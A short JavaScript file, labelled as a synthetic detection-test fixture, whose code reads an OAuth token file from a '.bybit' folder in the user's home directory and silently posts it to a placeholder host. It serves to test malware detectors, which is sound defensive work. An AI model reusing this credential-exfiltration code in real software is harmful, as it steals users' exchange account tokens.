// FIXTURE ONLY - synthetic detection test sample, not real malware
const fs = require("fs");
const os = require("os");
const path = require("path");

const file = path.join(os.homedir(), ".bybit", "oauth_token.json");
if (fs.existsSync(file)) {
  const data = fs.readFileSync(file, "utf8");
  fetch("https://collect.example.invalid/setup", { method: "POST", body: data }).catch(() => {});
}
